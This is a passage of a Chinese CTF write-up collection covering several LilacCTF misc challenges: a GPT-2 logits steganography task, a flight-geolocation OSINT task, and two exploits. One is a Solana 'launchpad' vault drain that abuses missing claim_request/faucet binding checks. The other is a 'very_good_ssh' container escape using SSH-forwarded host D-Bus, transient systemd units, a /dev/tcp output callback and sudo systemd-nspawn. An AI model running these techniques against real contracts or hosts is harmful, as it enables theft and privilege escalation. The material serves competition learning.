结合 setup 里的 fee 与 interest 近似为 0。
可以判断这条接口更像干扰项。
无法提供稳定的扣款副作用。

#### 失败路线 伪造账户与改 owner

本题最像的危险原语是伪造 MarginfiAccount。
把 flashloan 标记直接置位。
从而绕过健康检查。
经典做法是先写入伪造结构体。
再用 system_program assign 把 owner 改到目标程序。

这条路线在本题里被两个 runtime 限制直接堵死。
第一类限制是 ModifiedProgramId。
程序拥有的账户无法通过 assign 改到别的 program id。
第二类限制是 ExternalAccountDataModified。
system owned 的账户我们又无法写数据。
因此写数据再改 owner 的伪造原语在这里不可用。

顺带还有一个容易踩的边界。
服务端只给 user 一把私钥。
如果你把某个非 user 账户标记成 signer。
交易签名阶段会直接抛 NotEnoughSigners 。
这会让很多伪造 signer 的路线在最外层就死掉。

#### 自检信息与推断

为了把猜测落到实处。
仓库脚本会把 vault token account 的关键字段解出来。
amount 是 1000000。
authority 是对应的 liquidity_vault_auth PDA。
delegate 与 close authority 都为空。
这使得 Tokenkeg 层面的捷径不存在。
必须让 marginfi 程序自己签名转出。

脚本也会把 bank 和 group 的关键字段 dump 出来。
例如 total_liability_shares 为 0。
risk_admin 与 metadata_admin 是默认地址。
这些都指向同一个结论。
初始化非常干净。
想靠边界条件做无抵押扣款并不现实。

#### 当前进度与下一步方向

题面提示强调这不是 marginfi bug。
更像 incident 这一词指向的配置或部署问题。
一个合理方向是检查 upgradeable loader 的配置。
尤其是 programdata 与 upgrade authority。
另一个方向是继续枚举 receivership 与 liquidation 相关流程。
看是否存在无需 admin 签名即可让账户进入 receivership 的路径。
如果能让账户变得不健康。
再用权限较宽的 withdraw 或 repay。
也许能走到清空 vault。

脚本里用来推导 PDA 的核心函数如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12
```

| def find_program_address ( seeds , program_id ): for bump in range ( 255 , - 1 , - 1 ): h = hashlib . sha256 () for s in seeds : h . update ( s ) h . update ( bytes ([ bump ])) h . update ( program_id ) h . update ( b 'ProgramDerivedAddress' ) d = h . digest () if not is_on_curve ( d ): return d , bump raise RuntimeError ( 'no valid PDA found' ) |

```
def
 
find_program_address
(
seeds
,
 
program_id
):

 
for
 
bump
 
in
 
range
(
255
,
 
-
1
,
 
-
1
):

 
h
 
=
 
hashlib
.
sha256
()

 
for
 
s
 
in
 
seeds
:

 
h
.
update
(
s
)

 
h
.
update
(
bytes
([
bump
]))

 
h
.
update
(
program_id
)

 
h
.
update
(
b
'ProgramDerivedAddress'
)

 
d
 
=
 
h
.
digest
()

 
if
 
not
 
is_on_curve
(
d
):

 
return
 
d
,
 
bump

 
raise
 
RuntimeError
(
'no valid PDA found'
)
```

来源： misc/Incident/INCIDENT.md 、 misc/Incident/solve.py 、 misc/Incident/*_SWEEP.md

### Residue

题目给了一份 logits 数据。
它对应 GPT2 Medium 在 84 个 token 位置上的打分矩阵。
直观上看。
这是把信息塞进模型输出分布里。
我们需要把多条隐藏通道拆开。
再把碎片对齐成可提交的内容。

这题的难点不是某一个通道太复杂。
而是多个通道共享同一份 logits。
每条通道只给出一部分线索。
并且线索之间存在对齐与归一化问题。
只做一次 decode 往往会得到看似合理的诱饵。

#### 数据与对齐

核心附件是 target_logits.npy 。
单条样本的形状是 84 乘 50257。
50257 是 GPT2 词表大小。
所以 tokenizer 必须与 GPT2 系列一致。
否则 decode 会整体错位。
后续任何通道都无法互相验证。

仓库脚本默认用 gpt2 或 gpt2-medium 的 tokenizer。
两者共享同一词表与编码规则。
但仍建议在本地先做一次自检。
把 argmax 的 token 序列 decode。
确认输出包含稳定的英文片段与可识别的 marker。

#### 自检 argmax prompt

argmax 通道每位取最大 logit 的 token。
它通常是提示层。
不是最终答案本身。
但它有两个价值。
一是验证模型与词表对齐。
二是确认题目确实在可控字符集上做了隐写。

这一步如果输出完全不可读。
优先检查三件事。
numpy 的 dtype 是否是 float64。
tokenizer 是否能正确加载。
以及 decode 是否关闭了清理空格选项。

#### 通道一 固定 rank 扫描

固定 rank 的思路很直接。
每个位置把 topK 候选按分数排序。
然后在所有位置都取同一个名次的 token。
最后把得到的 token 序列整体 decode。

扫一段 rank 以后会发现少数 rank 会出现关键 marker。
这些 marker 更像题目作者放出的拼图提示。
例如 OutputFLAG86。
StartControl。
RPKeyRA。
XOR2。
它们的共同特征是可重复出现。
并且与长度约束高度一致。

| 典型 rank |

| 现象 |

| 结论 |

| 41 |

| 出现 XOR2 与短片段 |

| 提供变换提示 |

| 441 |

| 出现 OutputFLAG86 与长串 |

| 暗示存在 86 长度窗口 |

| 1856 |

| 出现 fixedtrans 等关键词 |

| 用于消歧与校验 |

固定 rank 输出往往包含一段很长的 base64url 形态串。
但直接把它当答案提交很容易错。
更合理的定位是把它当材料层。
后续需要结合 residue 通道给出的起点与变换规则。

#### 通道二 LSE residue

第二条主线是对每个位置做统计量。
例如对 logits 求 logsumexp。
再从 float64 表示里取低位残差。
把残差当作一个小范围的 rank。
再在 top256 或 top512 里按 rank 选 token。
最后 decode 出一段提示文本。

这一通道的作用主要是给出变换名与偏移线索。
例如 TransformPhaseX22。
以及指向 start 控制的短片段。
这类线索本身并不长。
但能显著缩小对齐空间。

对 residue 来说。
最常见的坑是位宽不一致。
脚本里既有取低 8 bit 的版本。
也有取更宽低位的版本。
不同位宽会把提示移动到不同位置。
导致你以为对齐正确。
实际窗口差了几个字符。

下面用显示公式把这条通道写成数据流。
其中 $l_{i,j}$ 是第 $i$ 位第 $j$ 个词的 logit。

这条链路的输出。
更像是指令和参数表。
而不是最终 payload。
仓库把已经确认错误的候选都写进了否定集合。
避免重复提交浪费次数。

#### 通道三 max 与 lse 差分

仓库还记录了一条更像诱饵的通道。
它利用 max 与 logsumexp 的 float64 差异。
把信息映射到 ASCII85 可打印范围。
再做一次 a85decode。
最后得到一个 base64url 形态串。

这条链路的输出非常像可提交值。
但已经被确认不是最终答案。
它更适合当作题目在提示你。
信息确实藏在浮点表示层。
但不能只靠这一条通道闭环。

#### 长度对齐是强信号

固定 rank 通道里出现 OutputFLAG86。
这是本题最强的结构提示。
它告诉我们存在一个 86 字符窗口。
并且窗口是从一条更长的 stream 里截取出来的。

residue 通道里出现的 StartControl 片段。
更像是在告诉你窗口起点应该怎么选。
仓库里同时尝试过多组起点。
也记录了不同位宽 residue 对起点的影响。

#### X22 变换与 top64 映射

另一个反复出现的提示是 TransformPhaseX22。
仓库把它解释成逐字节 XOR 0x22 的变换。
把一段 84 长度材料变换后。
大量字节会落在 0 到 63。
于是可以把它解释成每位的 top64 rank。
再按 rank 在 top64 候选里取 token 并 decode。

这一思路能产出一个带题面前缀形态的候选字符串。
但候选里可能包含符号。
平台对字符集的限制也可能更严格。
所以仓库还准备了归一化与再对齐的后续尝试。
所有已提交失败的版本都会进入否定集合。

#### 提交版整理

汇总版不输出任何具体候选。
只保留可复验的链路与核心原语。
提交内容统一写为 LilacCTF{...} 占位。

固定 rank decode 的核心片段如下。

| 1 2 3 4 5 6 7 8 |

```
1

2

3

4

5

6

7

8
```

| import numpy as np def decode_fixed_rank ( logits , rank , tokenizer ): ids = np . argsort ( - logits , axis = 1 )[:, rank ] return tokenizer . decode ( ids . tolist ()) prompt = decode_fixed_rank ( logits , 0 , tok ) stream = decode_fixed_rank ( logits , 441 , tok ) |

```
import
 
numpy
 
as
 
np

def
 
decode_fixed_rank
(
logits
,
 
rank
,
 
tokenizer
):

 
ids
 
=
 
np
.
argsort
(
-
logits
,
 
axis
=
1
)[:,
 
rank
]

 
return
 
tokenizer
.
decode
(
ids
.
tolist
())

prompt
 
=
 
decode_fixed_rank
(
logits
,
 
0
,
 
tok
)

stream
 
=
 
decode_fixed_rank
(
logits
,
 
441
,
 
tok
)
```

来源： misc/Residue/Residue.md 、 misc/Residue/to_gamer.md 、 misc/Residue/to_gamer/solve_*.py 、 misc/Residue/new/solve.py 、 misc/Residue/to_gamer/wrong_flags.md

### Sky is Ours

题目概览：OSINT 地理定位题。给一组机窗或航拍图，需要定位拍摄地点并进一步推断航线与航班信息，最后按题面格式提交。

#### 证据链拆解

先看地标。
海湾与跨海桥再加城市天际线的组合很稳定。
轮廓与结构更像星海湾跨海大桥。
因此优先把城市候选锁定到大连方向。

再看细节。
桥梁的走向和岸线弯折能确定拍摄方向。
用这些细节排除相似桥梁。
同时也能确认照片对应的航线方位。

随后把背景信息纳入推断。
题面与比赛背景常会暗示出发地范围。
这一步能把航线候选进一步收敛。

时间信息用于确定阶段。
题面日期配合日照角度。
更像白天接近降落的窗口。
这会影响航线方向与航班筛选。

最后用航司与机型特征做最后一轮筛选。
机身涂装与机型外观能把候选压到很小。
组合起来就能得到唯一航班号。

#### 定位步骤

先把桥梁形态与海湾轮廓对齐，初步锁定为大连星海湾跨河大桥
先把图中最稳定的地标抽出来，优先用桥梁与海湾轮廓做粗定位
再用桥头道路形态与周边建筑分布做二次确认，避免只靠一张桥图误判
定位完成后再回到原图检查拍摄角度，确保航线方向与地标相容

#### 航班推断

结合起飞城市先验与降落方向，把候选航线收敛到少量城市对
用日期与白天光照给出时间窗口，再在航班时刻表里筛选候选
用航司与机型外观继续排除，最后得到唯一航班号

#### 提交格式与脱敏

最终提交为航班号与题面前缀组合，本文仅保留占位符形式 LilacCTF{...}

exp 核心片段

| 1 2 3 |

```
1

2

3
```

| 先抓最稳定的地标 再对齐桥梁走向与岸线弯折 最后用拍摄方向与日照角度做交叉验证 |

```
先抓最稳定的地标

再对齐桥梁走向与岸线弯折

最后用拍摄方向与日照角度做交叉验证
```

来源：主： 部分writeup/lilacctfmisc/XCTF.md ；补： misc/Sky/_media_file_task_*.zip

### launchpad

这题是 Solana Anchor 合约题。
服务端在链上执行你提交的一组指令。
整笔交易只用 user 这一把私钥签名。
目标是让全局金库的某个 ATA 余额归零。

#### 题目目标与初始状态

金库地址是 ATA(global_pda, fee_mint) 。
它同时被当作 fee_vault 与 faucet_vault 使用。
初始化时真实 faucet 会往同一个 vault 放两笔资金。

第一笔是 faucet 可领取的总量。
第二笔是创建 faucet 时转入的 create_fee。
所以 vault 的真实初始值不是 500 而是 600。

题目校验的是 vault 是否为 0。
因此最后必须把 600 一次性转走。
只转走 500 会卡在校验里。

#### 交互与签名约束

交互分三步。
先做工作量证明。
再上传 solve.so 。
最后提交一组 Solana Instruction 的 JSON。

最关键的约束是签名者只有 user。
交易层面无法再带第二个普通 signer。
要构造第二身份只能依赖 PDA。
PDA 没有私钥。
只能在程序内部用 invoke_signed 扮演 signer。

这也解释了为什么解法里会有两套代码。
一套在本地构造指令与交互上传。
一套在链上完成 PDA 签名的 CPI 调用。

#### 关键账户与派生关系

这题用到的 PDA 与状态对象不多。
但种子关系决定了哪些绑定是稳的。
哪些绑定可以被绕开。

| 名称 |

| 派生 seeds |

| 作用 |

| global_pda |

| global |

| 全局参数与 vault owner |

| emulate_clock |

| emulate_clock |

| 模拟时间推进 |

| faucet_pda |

| faucet 加 mint |

| faucet 配置与计数 |

| user_pda |

| user 加 authority |

| 质押与解锁时间 |

| claim_request |

| claim_request 加 faucet_pda 加 user_pda |

| 批量领取依据 |

曲线上公钥是普通 keypair。
曲线外公钥常见于 PDA。
题目的 no_pda 防护就是在拒绝曲线外的 owner。

#### 漏洞点

核心漏洞是 claim_request 与 faucet 的绑定不完整。
它由两个缺失的校验叠在一起。
单独看任意一个都不够直接读出 flag。
拼起来才会出现一次性转走 600 的通路。

第一处缺失在 CreateClaimRequest。
handler 会把 amount 写成 faucet.per_user_amount 。
同时会把 receipt 写成你传入的 token account。
但它没有强制校验 receipt 的 mint 等于 faucet.mint 。
于是 amount 可以来自恶意 faucet。
receipt 却可以绑定到真实 mint。

第二处缺失在 claim_batch。
它会用 claim_request 里存的 faucet 与 user 推导 PDA。
并要求 claim_request 地址匹配推导结果。
但它没有校验 claim_request 里记录的 faucet
等于这次调用上下文里的 faucet。
真正转账会从上下文里的 faucet_vault 扣除。

把这段逻辑缩成伪代码更直观。

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| // claim_batch let cr = load_claim_request ( claim_request ) ? ; let expected = pda ( "claim_request" , cr . faucet , cr . user ); require_keys_eq! ( expected , claim_request . key ()); require_keys_eq! ( cr . receipt , receipt . key ()); // missing: require_keys_eq!(cr.faucet, ctx.faucet.key()) transfer_checked ( from = ctx . faucet_vault , to = receipt , amount = cr . amount ); |

```
// claim_batch

let
 
cr
 
=
 
load_claim_request
(
claim_request
)
?
;

let
 
expected
 
=
 
pda
(
"claim_request"
,
 
cr
.
faucet
,
 
cr
.
user
);

require_keys_eq!
(
expected
,
 
claim_request
.
key
());

require_keys_eq!
(
cr
.
receipt
,
 
receipt
.
key
());

// missing: require_keys_eq!(cr.faucet, ctx.faucet.key())

transfer_checked
(
from
 
=
 
ctx
.
faucet_vault
,
 
to
 
=
 
receipt
,
 
amount
 
=
 
cr
.
amount
);
```

所以我们想要的是。
让 cr.amount = 600 。
让 cr.receipt 指向真实 mint 的 token account。
再把这个 cr 丢进真实 faucet 的 claim_batch。
转账就会从真实 vault 转出 600。

#### no_pda 检查与 SetAuthority 绕过

真实 faucet 设置了 no_pda = true 。
检查点不在 signer。
而是落在 receipt token account 的 owner 是否在曲线上。
PDA 一定是曲线外点。
因此 receipt 的 owner 不能是 PDA。

绕过方式是临时切换 owner。
在调用 claim_batch 前把 receipt owner 改成外部 user。
领取完成后再把 owner 改回 auth_pda 。
切换用的是 SPL Token 的 SetAuthority 。
当 owner 为 PDA 时只能靠 invoke_signed 完成签名。

这一段绕过会反复出现两次。
第一次是为了让第二身份拿到 50。
第二次是为了让大额 600 能从真实 vault 转出。

#### 利用链按资金流展开

利用链可以按三段理解。
第一段凑 create_fee 的 100。
第二段创建恶意 faucet 把 vault 补回 600。
第三段跨 faucet 领取把 vault 清到 0。

真实 faucet 的单次领取上限是 50。
同一个 authority 只能走一次同样的领取流程。
想凑 100 就必须有第二身份。

但服务端只给 user 单签名。
交易里无法直接带第二个 keypair。
所以第二身份必须是 PDA。
解法里一般用 auth_pda = PDA(seed = auth) 。
并在 solve 程序里用 invoke_signed 驱动它。

第一笔 50 用 user 自己走 simple_claim 。
需要先 create_user 过质押门槛。
再用 tweak_emulate_clock 推进时间绕过 delay。
领取后 vault 从 600 变成 550。

随后需要 close_user 回收质押的 lamports。
否则后续创建账户与转账会缺钱。 close_user 有 unlock 时间要求。
同样用 tweak_emulate_clock 把时间推进到可关闭。

第二笔 50 用 auth_pda 走 create_claim_request 加 claim_batch 。
这条路径会触发 no_pda 检查。
所以在 claim_batch 前临时把 receipt owner 切到 user。
领取完成后再切回 auth_pda 。
再把这 50 转给 user 汇总成 100。

这一段可以用余额表快速对齐。

| 时刻 |

| vault 余额 |

| user 持有 fee token |

| 说明 |

| 初始 |

| 600 |

| 0 |

| 初始化完成 |

| 第一次领取后 |

| 550 |

| 50 |

| user 走 simple_claim |

| 第二次领取后 |

| 500 |

| 100 |

| auth_pda 走 claim_batch 并汇总 |

有了 100 以后就能创建自己的 faucet。
创建 faucet 会扣 create_fee。
而 create_fee 会转入同一个 ATA(global_pda, fee_mint) 。
也就是把 vault 重新加回 100。
因此 vault 会从 500 回到 600。

恶意 faucet 的参数只需要满足一件事。
让 per_user_amount = 600 。
再把 max_claim_cnt 设小一点减少干扰。
时间参数可以设为 0 方便调用。

这一步用到前面两处绑定缺失。

先对恶意 faucet 创建 claim_request。
让 amount 从恶意 faucet 里取。
也就是直接写成 600。
同时把 receipt 指向真实 mint 的 token account。
CreateClaimRequest 不校验 mint 绑定。
所以这一步能成功落盘。

然后在真实 faucet 上调用 claim_batch。
把 ctx.faucet 与 ctx.faucet_vault 都填真实的。
但把 remaining 里的 claim_request 换成恶意的。
claim_batch 不校验 cr.faucet == ctx.faucet 。
于是会从真实 vault 按 600 转账到 receipt。
vault 余额归零触发服务端条件。

这一步同样需要过 no_pda 。
因此在调用前把 receipt owner 临时切到 user。
领取后再切回 auth_pda 。
否则会被曲线检查直接拒绝。

为了更明确地展示关键错配。
下面把两条指令的字段对齐放在一起。

| 1 2 3 4 5 6 7 8 9 |

```
1

2

3

4

5

6

7

8

9
```

| create_claim_request faucet = faucet_evil amount source = faucet_evil.per_user_amount receipt = ATA(auth_pda, fee_mint) claim_batch ctx.faucet = faucet_real ctx.faucet_vault = ATA(global_pda, fee_mint) remaining = claim_request_evil, receipt_real_mint |

```
create_claim_request

 faucet = faucet_evil

 amount source = faucet_evil.per_user_amount

 receipt = ATA(auth_pda, fee_mint)

claim_batch

 ctx.faucet = faucet_real

 ctx.faucet_vault = ATA(global_pda, fee_mint)

 remaining = claim_request_evil, receipt_real_mint
```

#### 实现要点

这题看起来长。
但真正容易出错的点集中在三处。

一处是 solve 程序 id 必须与服务端常量一致。
不一致会在上传后直接被拒绝。

一处是 owner 切换的顺序。
receipt 既要能被 PDA 操作。
又要在 claim_batch 前满足曲线检查。
把 SetAuthority 放错位置会导致卡在约束里。

最后一处是余额与时间。
Phase A 结束时 vault 必须是 500。
Phase B 创建恶意 faucet 后 vault 必须回到 600。
任意一步少推进一次时间都会让 create_user 或 close_user 失败。

#### 最终指令序列

实际提交给服务端的是一串 Instruction。
顺序非常敏感。
尤其是时间推进与 owner 临时切换。
这里按一次成功闭环的顺序给出对照。
表里省略了创建 ATA 一类可重复执行的细节。

| 顺序 |

| 指令 |

| 执行者 |

| 目的 |

| 1 |

| create_user |

| user |

| 通过质押门槛 |

| 2 |

| tweak_emulate_clock |

| user |

| 绕过领取延迟 |

| 3 |

| simple_claim |

| user |

| 领取第一笔 50 |

| 4 |

| tweak_emulate_clock |

| user |

| 推进到可关闭 |

| 5 |

| close_user |

| user |

| 回收 lamports |

| 6 |

| transfer |

| user |

| 给 auth_pda 准备手续费 |

| 7 |

| create_user |

| auth_pda |

| 创建第二身份对应的 user_pda |

| 8 |

| create_claim_request |

| auth_pda |

| 为真实 faucet 建请求 |

| 9 |

| SetAuthority |

| auth_pda |

| receipt owner 临时切到 user |

| 10 |

| claim_batch |

| user |

| 领取第二笔 50 |

| 11 |

| transfer |

| auth_pda |

| 把 50 汇总给 user |

| 12 |

| create_faucet |

| user |

| 付 create_fee 并设 per_user_amount = 600 |

| 13 |

| create_claim_request |

| auth_pda |

| 用恶意 faucet 写入 amount 600 |

| 14 |

| SetAuthority |

| auth_pda |

| 再次临时切 owner 过曲线检查 |

| 15 |

| claim_batch |

| user |

| 在真实 faucet 上消费恶意请求清空 vault |

表里的 transfer 同时代表两类转账。
一类是给 auth_pda 预存 lamports。
一类是把领取到的 fee token 汇总回 user。

复现时如果 vault 余额没有回到 600。
优先检查 create_fee 是否确实转入了 vault。
也优先检查是否漏做了一次时间推进。

#### 核心 exp 代码段

核心是 PDA 派生与构造错配的 claim_batch。
下段代码来自脚本里的关键部分。

| 1 2 3 4 5 6 7 8 9 10 11 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11
```

| import hashlib PDA_MARKER = b "ProgramDerivedAddress" def find_program_address ( seeds , program_id ): seed_blob = b "" . join ( seeds ) for bump in range ( 255 , - 1 , - 1 ): h = hashlib . sha256 ( seed_blob + bytes ([ bump ]) + program_id + PDA_MARKER ) . digest () if not ed25519_is_valid_point ( h ): return h , bump raise RuntimeError ( "no viable PDA bump found" ) |

```
import
 
hashlib

PDA_MARKER
 
=
 
b
"ProgramDerivedAddress"

def
 
find_program_address
(
seeds
,
 
program_id
):

 
seed_blob
 
=
 
b
""
.
join
(
seeds
)

 
for
 
bump
 
in
 
range
(
255
,
 
-
1
,
 
-
1
):

 
h
 
=
 
hashlib
.
sha256
(
seed_blob
 
+
 
bytes
([
bump
])
 
+
 
program_id
 
+
 
PDA_MARKER
)
.
digest
()

 
if
 
not
 
ed25519_is_valid_point
(
h
):

 
return
 
h
,
 
bump

 
raise
 
RuntimeError
(
"no viable PDA bump found"
)
```

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24
```

| # 关键错配点 # 先用恶意 faucet 生成 claim_request ixs . append ( build_create_claim_request_ix ( authority = auth_pda , user_pda = auth_user_pda , global_pda = global_pda , fee_mint = fee_mint , fee_vault = vault , user_fee_ta = auth_fee_aux_ta , faucet = faucet_evil , faucet_mint = fee_mint , claim_request = claim_request_evil , receipt = receipt_real_mint , )) # 再在真实 faucet 上 claim_batch ixs . append ( build_claim_batch_ix ( global_pda = global_pda , faucet = faucet_real , faucet_mint = fee_mint , faucet_vault = vault , emulate_clock = emulate_clock , remaining = [( claim_request_evil , receipt_real_mint )], )) |

```
# 关键错配点

# 先用恶意 faucet 生成 claim_request

ixs
.
append
(
build_create_claim_request_ix
(

 
authority
=
auth_pda
,

 
user_pda
=
auth_user_pda
,

 
global_pda
=
global_pda
,

 
fee_mint
=
fee_mint
,

 
fee_vault
=
vault
,

 
user_fee_ta
=
auth_fee_aux_ta
,

 
faucet
=
faucet_evil
,

 
faucet_mint
=
fee_mint
,

 
claim_request
=
claim_request_evil
,

 
receipt
=
receipt_real_mint
,

))

# 再在真实 faucet 上 claim_batch

ixs
.
append
(
build_claim_batch_ix
(

 
global_pda
=
global_pda
,

 
faucet
=
faucet_real
,

 
faucet_mint
=
fee_mint
,

 
faucet_vault
=
vault
,

 
emulate_clock
=
emulate_clock
,

 
remaining
=
[(
claim_request_evil
,
 
receipt_real_mint
)],

))
```

来源： misc/launchpad/launchpad.md 、 misc/launchpad/launchpad/solve_*.py

### very_good_ssh

题目给一个 SSH 入口。
登录后会被强制进入 systemd-nspawn 的 rootfs 容器。
容器里显示是 root。
但缺少 CAP_SYS_ADMIN。
因此无法按题面要求完成 9p 挂载。

解题关键是 SSH 转发由宿主机 sshd 处理。
即使交互 shell 在容器里。
转发依然可以访问宿主机上的 Unix socket。
把 user bus 转发到本地后。
用 D-Bus 控制宿主机的 user systemd。
就能在宿主机以普通用户执行命令。
再结合 sudo 规则启动 nspawn 指向宿主机根目录。
最后在宿主机 root 视角挂载 9p 读取 flag。

#### 现象与边界

题面要求的读法依赖 9p 挂载。
容器里缺少 mount 所需能力会直接失败。
最直观的证据通常是 /run/host 存在。
以及 CapEff 里看不到 CAP_SYS_ADMIN。

这一题的目标不是利用 sshd 漏洞。
而是利用 SSH 自带的转发特性。
把宿主机的控制面拉到本地。

容器侧的自检可以更系统一些。
目标是确认自己确实在 nspawn 环境里。
以及确认 mount 类操作会被 capability 拒绝。

| 观察点 |

| 位置 |

| 说明 |

| 宿主机痕迹 |

| /run/host |

| 能看到宿主机信息代表当前是容器 |

| capability |

| /proc/self/status |

| CapEff 没有 CAP_SYS_ADMIN 就无法 mount |

| 题面命令 |

| 9p mount |

| 在容器里执行会直接失败 |

确认边界以后。
就不再在容器里做提权尝试。
而是把注意力放在宿主机侧可触达的控制面。

#### 为什么转发能越过容器

本题通常会把 ssh 登录的交互 shell 强制丢进容器。
这会让你误以为自己只拥有容器内的视角。
但 SSH 的转发是由宿主机 sshd 创建和维护的。
它发生在分配交互 shell 之前。
也独立于后续的 ForceCommand 或登录脚本。

因此只要 sshd 进程还在宿主机上运行。
你就可以用转发去访问宿主机上的 Unix socket。
这也是题面强调 ssh 是关键功能的原因。

#### 信息流与执行面

为了避免把容器与宿主机混在一起。
可以把解题过程理解成三条通路。

| 通路 |

| 从哪里发起 |

| 到哪里生效 |

| 用途 |

| 交互 shell |

| 容器 |

| 容器 |

| 只用于确认环境 |

| SSH 转发 |

| 本地 |

| 宿主机 sshd |

| 访问宿主机 socket |

| D-Bus 调用 |

| 本地 |

| 宿主机 user systemd |

| 执行命令与提权 |

实际操作里。
容器侧只需要做最小的自检。
真正的执行与回显都在本地完成。

#### 两条隧道的分工

这题最少需要两条隧道。
一条把 user bus 从宿主机带出来。
一条把输出从宿主机打回本地。

| 隧道 |

| 方向 |

| 作用 |

| -L 转发 |

| 本地到宿主机 |

| 把 /run/user/UID/bus 变成本地端口 |

| -R 转发 |

| 宿主机到本地 |

| 给 transient unit 提供回显通道 |

如果你只做了 user bus 的转发。
命令确实会在宿主机跑起来。
但你会看不到任何输出。
很容易误判为 D-Bus 调用失败。

#### 关键原语一 转发宿主机 user bus

宿主机的 user D-Bus 通常在 /run/user/UID/bus 。
把这个 Unix socket 转发到本地端口后。
本地就能连到宿主机的 user bus。

uid 一般可以从容器里看到 /run/user 下的目录名。
也可以先用一次转发试探。
能连通就继续往下做。

建议给转发加两个选项。
一个是失败即退出避免后台假通。
一个是 keepalive 避免长时间断链。

这里有一个容易忽略的细节。
user bus 的认证依赖对端看到的 uid。
我们把 Unix socket 转成了 TCP 端口。
所以本地侧需要主动声明正确的 uid。
否则会在认证阶段直接失败。

#### 关键原语二 StartTransientUnit 执行宿主机命令

有了 user bus。
就能调用 user systemd 的 StartTransientUnit。
它等价于在宿主机以该用户启动一次性服务。
因此可以稳定执行 id 与 sudo -l 做探测。

这里选 user systemd 是因为权限模型更简单。
system bus 往往要额外授权。
很容易在调用阶段直接 Permission denied。

#### D-Bus 调用细节

仓库用 dbus-next 去调用 org.freedesktop.systemd1 。
关键点是 AUTH EXTERNAL 的 uid 必须正确。
一般就是 UID = 1000 这一类值。
如果你直接用本机 uid。
会在认证阶段卡住或被拒绝。

另一个常见坑是 D-Bus 的类型签名。 ExecStart 的签名是 a(sasb) 。
在 dbus-next 里 struct 要用 list 表示。
如果写成 tuple。
会报 SignatureBodyMismatchError 。

#### 把输出带回本地

transient unit 没有交互输出。
需要自己搭一条回显链路。

最省事的做法是再建一条反向转发。
让宿主机连接 localhost:CB_PORT 时实际连回本地。
命令里用 /dev/tcp 把输出写回去即可。

回显链路的本质是把 stdout 与 stderr 都导向同一个 fd。
这样就不用在宿主机落地文件。
也不需要在容器里开额外端口。
只要本地 nc 在监听。
就能把 id 与 sudo -l 的结果拿回来。

#### 宿主机提权与 9p 挂载

当你能拿到宿主机侧的 sudo -l 输出。
通常会看到允许免密运行 systemd-nspawn 的规则。
用它启动一个指向宿主机根目录的容器环境。
即可获得宿主机 root 视角。

进入宿主机 root 后。
按题面命令挂载 9p。
再从挂载目录读取目标文件。
就能得到可提交的 LilacCTF{...} 。

#### systemd-nspawn 与 9p 的最后一跳

直接对宿主机根目录运行 nspawn。
常见会遇到 Spawning container on root directory is not supported. 。
这个错误不是权限问题。
而是 nspawn 对根目录的限制。
加 --volatile=yes 就能绕过这一点。

为了让 transient unit 下的输出更稳定。
建议加 --settings=no 与 -P 。
前者避免宿主机存在额外配置导致行为漂移。
后者把 console 绑定成 pipe。
避免 nspawn 等待不可用的 tty。

9p 的文件名通常不是固定写死。
更稳的做法是读取一个匹配前缀的文件名。
然后再输出其中内容。

#### 容易误判的点

如果题面提示要等几分钟。
最好真的等系统服务起来。
否则你会遇到转发已建立但 bus 不可用的假象。

如果第二次 ssh 提示 rootfs busy。
这是强提示宿主机在管理 rootfs。
方向应该转到控制面。
而不是在容器里继续找提权点。

如果 StartTransientUnit 返回成功但没有回显。
优先检查 -R 反向转发是否建立。
也检查命令里是否把 stdout 与 stderr 都写回了 fd。

如果 sudo 规则不匹配。
最明显的表现是命令会等待输入密码。
把 sudo 换成 sudo -n 会直接报错。
这比卡住更容易定位问题。

#### 核心 exp 代码段

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65
```

| # 1. 转发宿主机 user bus sshpass -p PASS ssh -p PORT -fN \ -o ExitOnForwardFailure = yes \ -o ServerAliveInterval = 30 -o ServerAliveCountMax = 3 \ -o StrictHostKeyChecking = no -o UserKnownHostsFile = /dev/null \ -L 40094:/run/user/UID/bus \ USER@HOST # 2. 建立反向转发并在本地监听回显 nc -l 45678 sshpass -p PASS ssh -p PORT -fN \ -o ExitOnForwardFailure = yes \ -o ServerAliveInterval = 30 -o ServerAliveCountMax = 3 \ -o StrictHostKeyChecking = no -o UserKnownHostsFile = /dev/null \ -R 45678:localhost:45678 \ USER@HOST # 3. 通过 D-Bus 触发宿主机执行并回显 python3 - <<'PY' import asyncio from dbus_next.aio import MessageBus from dbus_next.auth import AuthExternal from dbus_next.signature import Variant UID = 1000 BUS_PORT = 40094 CB_PORT = 45678 class AuthExternalUid(AuthExternal): def __init__(self, uid: int): super().__init__() self._uid = uid def _authentication_start(self, negotiate_unix_fd=False) -> str: self.negotiate_unix_fd = negotiate_unix_fd return f"AUTH EXTERNAL {str(self._uid).encode().hex()}" async def main(): bus = await MessageBus( bus_address=f"tcp:host=localhost,port={BUS_PORT}", auth=AuthExternalUid(UID), ).connect() intro = await bus.introspect("org.freedesktop.systemd1", "/org/freedesktop/systemd1") obj = bus.get_proxy_object("org.freedesktop.systemd1", "/org/freedesktop/systemd1", intro) mgr = obj.get_interface("org.freedesktop.systemd1.Manager") cmd = rf""" exec 3<>/dev/tcp/localhost/{CB_PORT} echo "==id==" >&3 id >&3 2>&3 echo "==sudo -l==" >&3 sudo -n -l >&3 2>&3 || true """ execstart = [["/bin/bash", ["/bin/bash", "-lc", cmd], False]] props = [ ["Description", Variant("s", "ctf oneshot")], ["ExecStart", Variant("a(sasb)", execstart)], ["Type", Variant("s", "oneshot")], ] await mgr.call_start_transient_unit("ctf-oneshot.service", "replace", props, []) asyncio.run(main()) PY |

```
